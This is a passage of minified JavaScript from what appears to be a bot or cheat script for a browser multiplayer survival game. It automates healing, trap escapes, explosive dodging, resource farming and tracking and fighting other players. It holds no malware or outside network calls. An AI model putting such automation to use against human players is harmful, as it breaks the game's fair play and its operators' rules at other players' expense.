    let healThreshold = Math.max(0.86, Math.min(0.997, 0.958 - botHealLearn * 0.0065)),
        trapHealThreshold = Math.max(0.9, Math.min(0.997, 0.968 - botHealLearn * 0.0055)),
        fightHealThreshold = Math.max(0.66, Math.min(0.93, healThreshold - 0.05));
    if (botInFight && botRoutine !== "none") botRoutine = "none";
    let botNeedHeal = Y < 0.9999, botCanHealNow = botNeedHeal && UQ > 0, botNearFullHpNow = Y >= .9985,
        botMustHealFull = !!(botCanHealNow && Y < .9995 && (!botInFight || !botNearFullHpNow));
    let botHealPulseGap = botHealPulseInterval(Q, J, botInFight), botRecentDanger = Q - botDangerLastDamageAt < 240 || Q - autoHealLastDamageAt < 240,
        botBurstDamageNow = botDamageNow > .028,
        botCriticalHealNow = !!(botCanHealNow && botInFight && (Y < Math.max(.74, fightHealThreshold + .07) || botDamageNow > .018 && Y < .95 || botBurstDamageNow && Y < .975 || botRecentDanger && Y < .9)),
        botDamageHealBurst = !!(botDamageNow > .009 && botCanHealNow && Y < .997 && Q - botLastHealPulseAt > Math.max(1, botHealPulseGap - (botBurstDamageNow ? 12 : 8)));
    if (botCanHealNow && (Q - botLastHealPulseAt > botHealPulseGap || botDamageHealBurst || botCriticalHealNow && Q - botLastHealPulseAt > 1 || botMustHealFull && Q - botLastHealPulseAt > 1)) {
        botLastHealPulseAt = Q;
        if (botCriticalHealNow) botForceHealUntil = Math.max(botForceHealUntil, Q + (Y < .42 ? 1200 : Y < .55 ? 980 : botBurstDamageNow ? 860 : 700));
        u8(!0)
    }
    if (botMustHealFull) botForceHealUntil = Math.max(botForceHealUntil, Q + 1400);
    let botHealHoldLimitNow = botHealHoldLimit();
    let botHealIntentWindow = Y < .36 ? 1280 : Y < .5 ? 1080 : Y < .66 ? 880 : Y < .8 ? 700 : 520;
    if (botInFight) botHealIntentWindow += 180;
    if (botRecentDanger) botHealIntentWindow += 220;
    if (botBurstDamageNow) botHealIntentWindow += 260;
    if (Q < botForceHealUntil && Y < .9) botHealIntentWindow += 180;
    let botHoldingFood = !!(A.item && A.item.isFood);
    if (botMustHealFull && !botHoldingFood) {
        botPlaceHoldType = "", botPlaceHoldUntil = 0;
        botSelectItem(botPreferredFoodItem(Y, botInFight, botRecentDanger || Q < botForceHealUntil));
        e6(sY.KeyQ);
        botHoldingFood = !!(A.item && A.item.isFood)
    }
    let botHealingIntent = botCanHealNow && (botMustHealFull || Q - botLastHealPulseAt <= botHealIntentWindow || Q < botForceHealUntil),
        botFoodStallToSword = !!(botInFight && botNearFullHpNow && !botRecentDanger && !botBurstDamageNow && !botCriticalHealNow && Q - autoHealLastDamageAt > 220 && Q - botDangerLastDamageAt > 220 && J && J.dist < 280);
    if (botFoodStallToSword) botHealingIntent = !1, botForceHealUntil = 0;
    let botHealingNow = botCanHealNow && (botMustHealFull || botHoldingFood && (botHealingIntent || !!(botFoodHoldSince && Q - botFoodHoldSince <= botHealHoldLimitNow))),
        botHealPriority = botCanHealNow && (botMustHealFull || botInFight || botRecentDanger || Q < botForceHealUntil);
    if (botFoodStallToSword && botHoldingFood) {
        botPlaceHoldType = "", botPlaceHoldUntil = 0, e6(sY.Digit2), botSelectPreferredSword();
        botHoldingFood = !1;
        botHealingNow = !1
    }
    let botEnemyTrapped = !!(J && botEnemyNearTrap(J, 62));
    let botNNFightCtx = "pvp", botNNFightStyle = "none";
    if (J && J.target) {
        let bNNItem = J.target.item ? J.target.item.name || "" : "", bNNRanged = bNNItem.includes("Musket") || bNNItem.includes("Sniper") || bNNItem.includes("Gunner"),
            bNNMelee = bNNItem.includes("Sword") || bNNItem.includes("Bat") || bNNItem.includes("Hammer") || bNNItem.includes("Axe"),
            bNNFood = !!(J.target.item && J.target.item.isFood);
        botNNFightCtx = botUtilityContextKey(J, botEnemyTrapped, bNNRanged, bNNMelee, botHealPriority);
        botNNFightStyle = botEnemyStyleKey(J, botEnemyTrapped, bNNRanged, bNNMelee, bNNFood)
    }
    let botNNFightLive = J ? botNNEvaluateDecision(J, Q, botNNFightCtx, botNNFightStyle, {
        phase: botInFight ? "fight_live" : "engage_live",
        enemyNearTrap: !!botEnemyTrapped
    }) : null;
    let isResourceTrapFlow = !1;
    let allResOver500 = UQ >= 500 && ZQ >= 500 && VQ >= 500 && vJ >= 500;
    if (allResOver500 && (botRoutine === "farm_wood" || botRoutine === "farm_stone")) botRoutine = "none";
    if (!isResourceTrapFlow) {
        if (botLastX !== null && botLastY !== null && botLastPosAt > 0) {
            let Y = Q - botLastPosAt;
            if (Y >= 120) {
                let $ = A.x - botLastX, H = A.y - botLastY, F = Math.hypot($, H),
                    G = A.isSnow ? 2.2 : 4.2, q = A.isSnow ? 760 : 500,
                    K = !!(botInFight || botRoutine !== "none" || J || pvpBotEnabled || Q < botForcedPvpUntil);
                if (K && F < G) {
                    if (!botStuckSince) botStuckSince = Q;
                    if (Q - botStuckSince > q && Q >= botUnstuckUntil) {
                        let B = Math.random() * Math.PI * 2;
                        botUnstuckX = Math.cos(B), botUnstuckY = Math.sin(B), botUnstuckUntil = Q + 420, botStuckSince = Q
                    }
                } else botStuckSince = 0;
                botLastX = A.x, botLastY = A.y, botLastPosAt = Q
            }
        } else botLastX = A.x, botLastY = A.y, botLastPosAt = Q
    } else botLastX = A.x, botLastY = A.y, botLastPosAt = Q;
    botKeyReset();
    let botExplosiveThreat = botNearestExplosiveThreat(280 + Math.max(0, botDangerLearn) * 8),
        botExplosiveStaticDanger = !!(botExplosiveThreat && botExplosiveThreat.dist < botExplosiveThreat.avoidDist),
        botEnemyExplosiveDanger = !!(J && J.target && J.target.item && J.dist < 260 && (() => {
            let T = J.target.item.name || "";
            return T.includes("Bomb") || T.includes("Nuke")
        })());
    if (botExplosiveStaticDanger || botEnemyExplosiveDanger) {
        let T = 0, D = 0;
        if (botExplosiveStaticDanger) T = -botExplosiveThreat.nx, D = -botExplosiveThreat.ny; else {
            let C = A.x - J.target.x, E = A.y - J.target.y, u = Math.hypot(C, E) || 1;
            T = C / u, D = E / u
        }
        if (!Number.isFinite(T) || !Number.isFinite(D) || Math.abs(T) + Math.abs(D) < 0.01) {
            let C = Math.random() * Math.PI * 2;
            T = Math.cos(C), D = Math.sin(C)
        }
        botPlaceHoldType = "", botPlaceHoldUntil = 0;
        let C = botNearestTrapNearSelf(92), E = !!(C && Math.hypot(C.x - A.x, C.y - A.y) <= Math.max(34, (C.size || 40) * 0.56));
        let botShotExplosiveNow = !1;
        if (E) y7(Math.atan2(C.y - A.y, C.x - A.x)), botSelectTrapBreakTool(!0), l.Space = !0; else if (botExplosiveStaticDanger && botExplosiveThreat && botExplosiveThreat.target) {
            let u = botExplosiveThreat.target.x - A.x, I = botExplosiveThreat.target.y - A.y;
            y7(Math.atan2(I, u)), e6(sY.Digit4);
            if (botSelectItem(botPreferredMusketItem())) l.Space = !0, botShotExplosiveNow = !0; else y7(Math.atan2(D, T))
        } else y7(Math.atan2(D, T));
        if (!botShotExplosiveNow && botHoldingFood && !botHealingNow && (Y > .965 || UQ <= 0)) e6(sY.Digit2), botSelectPreferredSword();
        if (J) botRecordPvpAction(Q, "evade", "pvp", J);
        if (J) botRecordDeathStep(Q, J, "evade", {
            inTrap: !!E,
            enemyTrapped: !!botEnemyTrapped,
            explosive: !0,
            stuck: !!(botStuckSince && Q - botStuckSince > (A.isSnow ? 820 : 560)),
            water: botWouldEnterWater(T, D, 94),
            holdingFood: !!botHoldingFood
        });
        botSetMove(T, D, !0, T, D), nJ();
        return
    }
    let H = botNearestTrapNearSelf(95);
    let botTrapSize = H ? H.size || 40 : 40,
        botTrapBlockRadius = Math.max(34, Math.min(66, botTrapSize * 0.58 + botTrapBreakLearn * 1.8)),
        botTrapBlockingSelf = !!(H && Math.hypot(H.x - A.x, H.y - A.y) <= botTrapBlockRadius);
    if (botHoldingFood && !botHealingNow && (Y > .965 || UQ <= 0)) {
        if (botTrapBlockingSelf) botSelectBreakTool(); else e6(sY.Digit2), botSelectPreferredSword()
    }
    let botTrapIsOwn = !!(H && botOwnTraps.some((T) => Math.hypot(H.x - T.x, H.y - T.y) <= 90));
    let botBreakEnemyTrap = !!H && !botTrapIsOwn;
    let botEnemyTrapCaught = !!(botTrapBlockingSelf && botBreakEnemyTrap);
    if (botEnemyTrapCaught && Q - botLastEyeLearnAt > 900) {
        botLastEyeLearnAt = Q;
        let T = A.skin && A.skin.name === "Eye" ? 1 : 0.8;
        if (botAdjustEyeLearn(T)) botSaveSpikeMemory()
    } else if (!botEnemyTrapCaught && botEyeLearn > 0 && Q - botLastEyeLearnAt > 4200) {
        botLastEyeLearnAt = Q;
        if (botAdjustEyeLearn(-1)) botSaveSpikeMemory()
    }
    if (botTrapBlockingSelf) {
        if (!botInTrapSince) {
            botInTrapSince = Q;
            botInTrapWasBig = !!H && (H.size || 40) >= 60
        }
    } else {
        if (botInTrapSince) {
            let T = Q - botInTrapSince, D = botTrapBreakLearn;
            if (botInTrapWasBig) {
                if (T > 1800) botTrapBreakLearn = Math.min(28, botTrapBreakLearn + 2); else if (T < 900) botTrapBreakLearn = Math.max(0, botTrapBreakLearn - 1)
            } else if (T > 2400) botTrapBreakLearn = Math.min(28, botTrapBreakLearn + 1); else if (T < 850 && botTrapBreakLearn > 0) botTrapBreakLearn = Math.max(0, botTrapBreakLearn - 1);
            if (botTrapBreakLearn !== D) botSaveSpikeMemory()
        }
        botInTrapSince = 0, botInTrapWasBig = !1
    }
    let botSelfTrapped = botTrapBlockingSelf;
    let botInTrapLongEnoughForBreak = !!botInTrapSince && Q - botInTrapSince >= 1000;
    let botSpikeCircle = botSelfTrapped ? botSpikeCircleAroundSelf(Math.max(124, botTrapBlockRadius + 62)) : null;
    if (botSelfTrapped && botSpikeCircle && botSpikeCircle.circle && Q - botLastSpikeCirclePenaltyAt > 900) {
        botLastSpikeCirclePenaltyAt = Q;
        let T = !1, D = botCombatLearn, C = botTrapLearn, E = botSpikeLearn, u = botDangerLearn, I = botTrapBreakLearn;
        botCombatLearn = Math.max(-34, botCombatLearn - 3);
        botTrapLearn = Math.max(-24, botTrapLearn - 2);
        botSpikeLearn = Math.max(-24, botSpikeLearn - 2);
        botDangerLearn = Math.min(40, botDangerLearn + 2);
        botTrapBreakLearn = Math.min(28, botTrapBreakLearn + 2);
        if (botCombatLearn !== D || botTrapLearn !== C || botSpikeLearn !== E || botDangerLearn !== u || botTrapBreakLearn !== I) T = !0;
        if (J && J.target) {
            let P = J.target.item ? J.target.item.name || "" : "", X = P.includes("Musket"),
                U = P.includes("Sword") || P.includes("Bat") || P.includes("Hammer"),
                L = botUtilityContextKey(J, botEnemyTrapped, X, U, botHealPriority);
            if (botAdjustUtilityLearn(L, -2)) T = !0;
            if (botAdjustUtilityLearn(L + "|a:trap", -1)) T = !0;
            if (botAdjustUtilityLearn(L + "|a:spike", -1)) T = !0;
            if (botAdjustUtilityLearn(L + "|a:food", -1)) T = !0
        }
        if (T) botSaveSpikeMemory()
    }
    let botTrapEnemyClose = !!(J && J.dist < 138);
    if (!isResourceTrapFlow && botTrapBlockingSelf && botTrapEnemyClose && !botHealingNow) {
        let T = J && J.target ? Math.atan2(J.target.y - A.y, J.target.x - A.x) : Math.atan2(J && J.dy || 0, J && J.dx || 0);
        y7(T), botSelectBatKnock();
        if (Q - botLastBatAt > 120) l.Space = !0, botLastBatAt = Q;
        botBatKnockUntil = Q + 180;
        botSetMove(0, 0, !1), nJ();
        return
    }
    if (botSelfTrapped && UQ > 0 && Y < trapHealThreshold && Q - botLastTrapHealAt > 180) {
        botLastTrapHealAt = Q, u8();
        return
    }
    if (!isResourceTrapFlow && !botEnemyTrapped && H && botTrapBlockingSelf && !botInTrapLongEnoughForBreak && !botHealingNow) {
        y7(Math.atan2(H.y - A.y, H.x - A.x)), botSelectTrapBreakTool(botBreakEnemyTrap || botInFight), botSetMove(0, 0, !1), nJ();
        return
    }
    if (!isResourceTrapFlow && !botEnemyTrapped && H && botTrapBlockingSelf && botInTrapLongEnoughForBreak) {
        y7(Math.atan2(H.y - A.y, H.x - A.x)), botSelectTrapBreakTool(botBreakEnemyTrap || botInFight), l.Space = !0, nJ();
        return
    }
    let botSuddenStopBreakReady = !!(botStuckSince && Q - botStuckSince >= (botInFight ? 220 : 320));
    if (!isResourceTrapFlow && !botTrapBlockingSelf && !botHealingNow && botSuddenStopBreakReady) {
        let T = botNearestBreakableObstacle(botInFight ? 112 : 100);
        if (T && T.target) {
            let D = T.target.type === V.trap,
                C = !!(D && botOwnTraps.some((E) => Math.hypot(T.target.x - E.x, T.target.y - E.y) <= 90));
            y7(Math.atan2(T.dy, T.dx));
            if (D) botSelectTrapBreakTool(botInFight || !C); else botSelectBreakTool();
            l.Space = !0, nJ();
            return
        }
    }
    let botPvpStuckLongEnoughForBreak = !!(botInFight && botStuckSince && Q - botStuckSince >= 1000);
    if (!isResourceTrapFlow && botPvpStuckLongEnoughForBreak && !botTrapBlockingSelf) {
        let T = botNearestBreakableObstacle(104);
        if (T) {
            y7(Math.atan2(T.dy, T.dx)), botSelectBreakTool(), l.Space = !0, nJ();
            return
        }
    }
    if (!isResourceTrapFlow && Q < botUnstuckUntil) {
        y7(Math.atan2(botUnstuckY, botUnstuckX)), botSetMove(botUnstuckX, botUnstuckY, !1), nJ();
        return
    }
    let botBoostingChase = Q < botBoostRideUntil || Q < botBoostPadUntil || botPlaceHoldType === "boost";
    if (botBoostingChase && (botRoutine === "farm_wood" || botRoutine === "farm_stone")) botRoutine = "none";
    if (botRoutine === "none" && ZQ < 200 && VQ < 200 && !botInFight && !botBoostingChase && !botBodyguardActive) {
        botRoutine = "farm_wood";
        botWoodStart = ZQ, botStoneStart = VQ, botTrapDecision = null
    }
    if (botRoutine === "farm_wood" && !botEnemyTrapped && !botInFight && !botBoostingChase) {
        if (ZQ >= botWoodStart + 30) botRoutine = "farm_stone"; else {
            let Y = botNearestResource([V.wood]);
            if (Y) {
                y7(Math.atan2(Y.dy, Y.dx)), e6(sY.Digit1), botSelectItem(botPreferredGatherTool(V.wood)), botSetMove(Y.nx, Y.ny, !1), Y.dist < 210 && (l.Space = !0), nJ();
                return
            }
        }
    }
    if (botRoutine === "farm_stone" && !botEnemyTrapped && !botInFight && !botBoostingChase) {
        if (VQ >= botStoneStart + 30) botRoutine = "none"; else {
            let Y = botNearestResource([V.stone]);
            if (Y) {
                y7(Math.atan2(Y.dy, Y.dx)), e6(sY.Digit1), botSelectItem(botPreferredGatherTool(V.stone)), botSetMove(Y.nx, Y.ny, !1), Y.dist < 210 && (l.Space = !0), nJ();
                return
            }
        }
    }
    if (botRoutine === "place_trap") {
        if (botTrapDecision === null) botTrapDecision = Math.random() < 0.8;
        if (!botTrapDecision) {
            botRoutine = "none", botTrapDecision = null
        } else if (ZQ < 30 || VQ < 30) botRoutine = "farm_wood"; else {
            botTrapExpectedX = A.x, botTrapExpectedY = A.y;
            botSelectTrapSlot(botPreferredTrapItem()), l.Space = !0, nJ(), botOwnTraps.push({x: A.x, y: A.y, until: Q + 180000}), botTrapX = null, botTrapY = null, botTrapDecision = null, botTrapSeekUntil = Q + 6000, botRoutine = "seek_trap";
            return
        }
    }
    if (botRoutine === "seek_trap") {
        if (Q > botTrapSeekUntil) {
            botRoutine = "none", botTrapX = botTrapY = null, botTrapExpectedX = botTrapExpectedY = null
        }
        if (botTrapX === null || botTrapY === null) {
            let Y = null, $ = Number.POSITIVE_INFINITY;
            for (let H = 0; H < jJ.length; H++) {
                let F = jJ[H];
                if (!F || F.isDead || F.type !== V.trap) continue;
                let G = F.x - (botTrapExpectedX ?? A.x), q = F.y - (botTrapExpectedY ?? A.y), K = G * G + q * q;
                if (K < $) $ = K, Y = F
            }
            if (Y) botTrapX = Y.x, botTrapY = Y.y
        }
        let Y = botTrapX, $ = botTrapY;
        if (Y === null || $ === null) {
            Y = botTrapExpectedX, $ = botTrapExpectedY
        }
        if (Y !== null && $ !== null) {
            let H = Y - A.x, F = $ - A.y, G = Math.hypot(H, F) || 1;
            if (G <= 32) {
                botSitUntil = Q + 20000, botRoutine = "sit", botSetMove(0, 0, !1), nJ();
                return
            }
            y7(Math.atan2(F, H)), botSetMove(H / G, F / G, !1), nJ();
            return
        }
        botSetMove(0, 0, !1), nJ();
        return
    }
    if (botRoutine === "sit") {
        botSetMove(0, 0, !1), nJ();
        if (Q >= botSitUntil) {
            if (typeof FJ !== "undefined" && FJ && FJ.length > 0 && Math.random() < 0.5) {
                let Y = Math.floor(Math.random() * FJ.length);
                t5(Y)
            }
            botPostUntil = Q + 5000, botWanderUpdatedAt = 0, botRoutine = "post_wander"
        }
        return
    }
    if (botRoutine === "post_wander") {
        if (Q - botWanderUpdatedAt > 1800) {
            botWanderUpdatedAt = Q;
            let Y = Math.random() * Math.PI * 2;
            botWanderX = Math.cos(Y), botWanderY = Math.sin(Y)
        }
        botSetMove(botWanderX, botWanderY, !1), nJ();
        if (Q >= botPostUntil) botRoutine = "none";
        return
    }
    let botTrackHoldFight = !!(!botBodyguardActive && !botBountyStrictIdle && !botBountyHuntActive && pvpBotEnabled && botTrackedEnemyId !== -1 && botTrackedLostUntil > Q),
        botNeededTypes = [];
    if (UQ < 500) botNeededTypes.push(V.food);
    if (ZQ < 500) botNeededTypes.push(V.wood);
    if (VQ < 500) botNeededTypes.push(V.stone);
    if (vJ < 500) botNeededTypes.push(V.goldStone);
    if (botNeededTypes.length > 0 && !botInFight && !botTrackHoldFight && !botEnemyTrapped && !botBoostingChase && !botBountyHuntActive && !botBodyguardActive) {
        let $ = botNearestResource(botNeededTypes);
        if (!$) $ = botNearestResource([V.food, V.wood, V.stone, V.goldStone]);
        if ($) {
            let H = $.target ? $.target.type : V.wood;
            y7(Math.atan2($.dy, $.dx)), e6(sY.Digit1), botSelectItem(botPreferredGatherTool(H)), botSetMove($.nx, $.ny, !1), $.dist < 210 && (l.Space = !0), nJ();
            return
        }
    }
    if (!botBodyguardActive && !botBountyStrictIdle && !botBountyHuntActive && !botTrainModeLock && !J) J = botScreenVisionEnabled ? botNearestEnemy(!0) : botNearestEnemy();
    if (!botBodyguardActive && !botBountyStrictIdle && !botBountyHuntActive && !botTrainModeLock && !J && !botScreenVisionEnabled) J = botNearestMinimapPlayer();
    if (J && !botBountyHuntActive && !botBodyguardActive && (!botTrainModeLock || J.target && J.target.id === botTrainTargetId)) botTrySay1v1(J, Q);
    if (J && !botBountyHuntActive && !botBodyguardActive && (!botTrainModeLock || J.target && J.target.id === botTrainTargetId)) botTrainMaybeCoach(J, Q);
    if (J && !botBodyguardActive && (pvpBotEnabled || Q < botForcedPvpUntil || botInFight) && (!botTrainModeLock || J.target && J.target.id === botTrainTargetId)) botTryLeaveClanForFight(J, Q);
    if (!botBountyStrictIdle && (pvpBotEnabled || Q < botForcedPvpUntil) && (!botTrainModeLock || !!(J && J.target && J.target.id === botTrainTargetId))) {
        let H = botBodyguardActive ? J : null,
            pT = botBodyguardActive ? null : botScreenVisionEnabled ? botNearestEnemy(!0) || botNearestPvpTarget() : botNearestPvpTarget();
        if (botTrainModeLock) pT = J && J.target && J.target.id === botTrainTargetId ? J : null;
        if (botBodyguardActive) {
            H = J;
            if (!H && pvpBotEnabled && botTrackedEnemyId !== -1 && botTrackedLostUntil > Q) {
                H = botEnemyById(botTrackedEnemyId);
                if (!H) {
                    let B = botPredictTrackedPosition(170), G = B.x - A.x, q = B.y - A.y, K = Math.hypot(G, q) || 1;
                    H = {target: null, dx: G, dy: q, dist: K, nx: G / K, ny: q / K}
                }
            }
        } else if (botBountyHuntActive) {
            H = botBountyCurrentTarget(Q);
            if (!H) H = botBountyLastSeenVector(Q)
        } else {
            if (pvpBotEnabled && botTrackedEnemyId !== -1) H = botEnemyById(botTrackedEnemyId);
            if (!H && pvpBotEnabled && botTrackedEnemyId !== -1 && botTrackedLostUntil > Q) {
                if (pT && pT.target && pT.dist < 280) H = pT; else {
                    let B = botPredictTrackedPosition(140), G = B.x - A.x, q = B.y - A.y, K = Math.hypot(G, q) || 1;
                    H = {target: null, dx: G, dy: q, dist: K, nx: G / K, ny: q / K}
                }
            }
            if (botScreenVisionEnabled && H && H.target && !botEnemyOnScreen(H.target)) {
                if (pvpBotEnabled && botTrackedEnemyId !== -1 && botTrackedLostUntil > Q) {
                    let B = botPredictTrackedPosition(170), G = B.x - A.x, q = B.y - A.y, K = Math.hypot(G, q) || 1;
                    H = {target: null, dx: G, dy: q, dist: K, nx: G / K, ny: q / K}
                } else H = null
            }
            if (!H && pvpBotEnabled && botTrackedEnemyId !== -1 && botTrackedLostUntil > Q) {
                let B = botPredictTrackedPosition(170), G = B.x - A.x, q = B.y - A.y, K = Math.hypot(G, q) || 1;
                H = {target: null, dx: G, dy: q, dist: K, nx: G / K, ny: q / K}
            }
            if (!H) H = pT || (botScreenVisionEnabled ? null : botNearestPvpTarget())
        }
        if (botTrainModeLock && (!H || !H.target || H.target.id !== botTrainTargetId)) H = null;
        if (H && H.target) {
            let G = A.isSnow || H.target.isSnow ? 3400 : 2200;
            if (H.target.clanName) G += 1400;
            if (botBodyguardActive) G = Math.max(1800, Math.floor(G * .78));
            botUpdateTrackedEnemyState(H.target, Q), botTrackedLostUntil = Q + G;
            if (!botBodyguardActive) botTrySay1v1(H, Q)
        } else if (!botBountyHuntActive && pvpBotEnabled && Q >= botTrackedLostUntil) botTrackedEnemyId = -1, botTrackedEnemyAt = 0, botTrackedEnemyVx = 0, botTrackedEnemyVy = 0;
        J = H;
        if (botScreenVisionEnabled) botVisionNow = botUpdateScreenVision(Q, J), botVisionLock = botVisionHasLock(Q, J);
        if (!botInFight && J) {
            let botTrackPursuitNow = !!(!botBountyHuntActive && pvpBotEnabled && botTrackedEnemyId !== -1 && botTrackedLostUntil > Q);
            if ((pvpBotEnabled || Q < botForcedPvpUntil) && J.dist < 620 && (!botScreenVisionEnabled || botVisionLock || botBountyHuntActive || botTrackPursuitNow)) botInFight = !0
        }
        botWaterFightAvoid = !!botInFight;
        botWaterTrackingBypass = !!(J && !botInFight);
        let botFightThreats = botBountyHuntActive || botBodyguardActive ? [] : botNearbyFightEnemies(540), botMultiThreatActive = botFightThreats.length > 1,
            botClosestThreatDist = botFightThreats.length > 0 ? botFightThreats[0].dist : Number.POSITIVE_INFINITY;
        if (botTrainModeLock && botTrainTargetId !== -1 && botFightThreats.length > 0) {
            botFightThreats = botFightThreats.filter((G) => G && G.target && G.target.id === botTrainTargetId);
            botMultiThreatActive = botFightThreats.length > 1, botClosestThreatDist = botFightThreats.length > 0 ? botFightThreats[0].dist : Number.POSITIVE_INFINITY
        }
        if (botFightThreats.length > 0) {
            if (botMultiThreatActive) {
                let G = null, q = -1e9;
                for (let K = 0; K < botFightThreats.length; K++) {
                    let B = botFightThreats[K], W = botThreatPriority(B, Q, botMultiThreatId);
                    if (W > q) q = W, G = B
                }
                let K = botFightThreats.find((B) => B.target && B.target.id === botMultiThreatId);
                if (K && Q < botMultiThreatSwitchAt) {
                    let B = botThreatPriority(K, Q, botMultiThreatId) + 14;
                    if (q <= B + 18) G = K
                }
                if (!G) G = botFightThreats[0];
                J = G, botMultiThreatId = G.target && G.target.id !== void 0 ? G.target.id : -1, botMultiThreatSwitchAt = Q + ((A.health || 1) < 0.7 ? 120 : 180)
            } else {
                botMultiThreatId = botFightThreats[0].target.id, botMultiThreatSwitchAt = Q + 220;
                J = botFightThreats[0]
            }
        } else botMultiThreatId = -1, botMultiThreatSwitchAt = 0;
        if (botScreenVisionEnabled) botVisionNow = botUpdateScreenVision(Q, J), botVisionLock = botVisionHasLock(Q, J);
        if (!J) {
            botFightTargetId = -1;
            botFightUnderperformSince = 0, botFightSuccessStreak = 0, botFightFailStreak = 0;
            botContinuousDamageTargetId = -1, botContinuousDamageUntil = 0, botContinuousDamageAccum = 0, botContinuousDamageStreak = 0, botContinuousDamageLastAt = 0, botContinuousDamageRewardAt = 0;
            botTrapRingLock = "", botTrapRingLockTargetId = -1, botTrapSniperPlan = !1, botTrapSniperTargetId = -1, botTrapSniperPlaced = 0, botLastTrapSniperAt = 0;
            if (botBodyguardActive) {
                let F = botBodyguardFollowVector(botBodyguardProtectTarget, Q);
                if (F) {
                    y7(Math.atan2(F.dy, F.dx)), botSetMove(F.nx, F.ny, !1, F.nx, F.ny), nJ();
                    return
                }
            }
            if (Q - botWanderUpdatedAt > 2400 || botWanderX === 0 && botWanderY === 0) {
                botWanderUpdatedAt = Q;
                let F = Math.random() * Math.PI * 2;
                botWanderX = Math.cos(F), botWanderY = Math.sin(F)
            }
            botSetMove(botWanderX, botWanderY, !1), nJ();
            return
        }
        if (!botBodyguardActive) botTryLeaveClanForFight(J, Q);
        let F = botEnemyNearTrap(J, 62), G = J.target && J.target.item ? J.target.item.name || "" : "",
            q = G.includes("Musket"), K = G.includes("Sword") || G.includes("Bat") || G.includes("Hammer"),
            B = J.target && J.target.item && J.target.item.isFood, W0 = F ? botNearestTrapToEnemy(J, 90) : null,
            W1 = F ? botNearestOwnTrapToEnemy(J, 160) : null,
            botOwnTrapCatchRadius = W1 && W1.target ? Math.max(82, Math.min(132, (W1.target.size || 40) + 34)) : 82,
            enemyOnOwnTrap = !!(W1 && W1.target && W1.dist <= botOwnTrapCatchRadius),
            enemyStyleKey = botEnemyStyleKey(J, F, q, K, B), enemySkillBias = J.target && J.target.id !== void 0 ? botEnemySkillBias(J.target.id) : 0,
            enemyStyleBaseBias = botEnemyStyleLearnBias(enemyStyleKey), enemyStyleTrapBias = botEnemyStyleLearnBias(enemyStyleKey + "|a:trap"),
            enemyStyleSpikeBias = botEnemyStyleLearnBias(enemyStyleKey + "|a:spike"), enemyStyleBoostBias = botEnemyStyleLearnBias(enemyStyleKey + "|a:boost"),
            enemyStyleSwordBias = botEnemyStyleLearnBias(enemyStyleKey + "|a:sword"), enemyStyleHealBias = botEnemyStyleLearnBias(enemyStyleKey + "|a:heal"),
            enemyStyleBatBias = botEnemyStyleLearnBias(enemyStyleKey + "|a:bat"), enemyStyleMusketBias = botEnemyStyleLearnBias(enemyStyleKey + "|a:musket"),
            bUBase = botUtilityContextKey(J, F, q, K, botHealPriority), botPlanMode = botChoosePvpPlan(J, Q, bUBase, enemyStyleKey),
            bU = bUBase + "|plan:" + botPlanMode, bUBias = botUtilityLearnBias(bU),
            bUTrapBias = botUtilityLearnBias(bU + "|a:trap"), bUSpikeBias = botUtilityLearnBias(bU + "|a:spike"),
            bUBoostBias = botUtilityLearnBias(bU + "|a:boost"), bUSwordBias = botUtilityLearnBias(bU + "|a:sword"),
            bUHealBias = botUtilityLearnBias(bU + "|a:heal"), bUBatBias = botUtilityLearnBias(bU + "|a:bat"), bUMusketBias = botUtilityLearnBias(bU + "|a:musket"),
            bUActionSwordBias = botActionMemoryBias(bU, "sword"), bUActionTrapBias = botActionMemoryBias(bU, "trap"),
            bUActionSpikeBias = botActionMemoryBias(bU, "spike"), bUActionBoostBias = botActionMemoryBias(bU, "boost"),
            bUActionHealBias = botActionMemoryBias(bU, "heal") + botActionMemoryBias(bU, "food") * .55,
            bUActionBatBias = botActionMemoryBias(bU, "bat"), bUActionMusketBias = botActionMemoryBias(bU, "musket"),
            bUDpsBias = botUtilityLearnBias(bU + "|dps"), bUChainBias = botUtilityLearnBias(bU + "|chain"),
            botTrapRingContext = bU + "|ring:" + (enemyOnOwnTrap ? "1" : "0"),
            botTrapRingBias = botUtilityLearnBias(botTrapRingContext + "|a:spike");
        if (enemyOnOwnTrap && W1 && W1.target) W0 = W1.target;
        let enemyTrapCatchRadius = W0 ? Math.max(56, Math.min(112, (W0.size || 40) * 0.62 + 16)) : 0,
            enemyTrapActualDist = W0 && J.target ? Math.hypot((W0.x || 0) - (J.target.x || 0), (W0.y || 0) - (J.target.y || 0)) : Number.POSITIVE_INFINITY,
            enemyTrapReadyForSpike = !!(enemyOnOwnTrap || W0 && Number.isFinite(enemyTrapActualDist) && enemyTrapActualDist <= enemyTrapCatchRadius);
        let enemyDecisionBlend = .18;
        bUBias += enemyStyleBaseBias * (.42 * enemyDecisionBlend) + Math.max(0, enemySkillBias) * (.12 * enemyDecisionBlend);
        bUTrapBias += enemyStyleTrapBias * (.58 * enemyDecisionBlend) + Math.max(0, enemySkillBias) * (.05 * enemyDecisionBlend);
        bUSpikeBias += enemyStyleSpikeBias * (.58 * enemyDecisionBlend) + Math.max(0, enemySkillBias) * (.04 * enemyDecisionBlend);
        bUBoostBias += enemyStyleBoostBias * (.56 * enemyDecisionBlend) + Math.max(0, enemySkillBias) * (.05 * enemyDecisionBlend);
        bUSwordBias += enemyStyleSwordBias * (.58 * enemyDecisionBlend) + Math.max(0, enemySkillBias) * (.05 * enemyDecisionBlend);
        bUHealBias += enemyStyleHealBias * (.52 * enemyDecisionBlend) + Math.max(0, enemySkillBias) * (.06 * enemyDecisionBlend);
        bUBatBias += enemyStyleBatBias * (.56 * enemyDecisionBlend) + Math.max(0, enemySkillBias) * (.04 * enemyDecisionBlend);
        bUMusketBias += enemyStyleMusketBias * (.58 * enemyDecisionBlend) + Math.max(0, enemySkillBias) * (.05 * enemyDecisionBlend);
        bUSwordBias += bUActionSwordBias;
        bUTrapBias += bUActionTrapBias;
        bUSpikeBias += bUActionSpikeBias;
        bUBoostBias += bUActionBoostBias;
        bUHealBias += bUActionHealBias;
        bUBatBias += bUActionBatBias;
        bUMusketBias += bUActionMusketBias;
        let bUNN = botNNEvaluateDecision(J, Q, bU, enemyStyleKey, {
            phase: "fight",
            enemyNearTrap: !!F,
            enemyOnOwnTrap: !!enemyOnOwnTrap
        });
        if (bUNN) {
            bUBias += Math.max(-6, Math.min(6, (bUNN.base || 0) * 2.2));
            bUSwordBias += Math.max(-7, Math.min(7, (bUNN.actions.sword || 0) * 2.8));
